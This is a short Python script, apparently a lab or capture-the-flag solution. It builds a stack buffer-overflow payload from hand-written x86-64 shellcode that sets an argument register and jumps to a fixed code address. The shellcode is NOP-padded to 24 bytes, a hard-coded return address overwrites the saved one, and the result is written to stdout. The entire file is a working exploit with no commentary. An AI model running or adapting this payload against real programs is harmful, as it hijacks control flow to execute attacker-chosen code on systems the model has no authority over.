#!/usr/bin/env python3
import sys
shellcode=b"\x48\x83\xec\x08\xbf\x04\x00\x00\x00"
shellcode+=b"\x48\xb8\x87\x1a\x40\x00\x00\x00\x00\x00\xff\xe0"
payload=shellcode+b"\x90"*(24-len(shellcode))
payload+=(0x721000800FD0).to_bytes(8,"little")
sys.stdout.buffer.write(payload+b"\n")
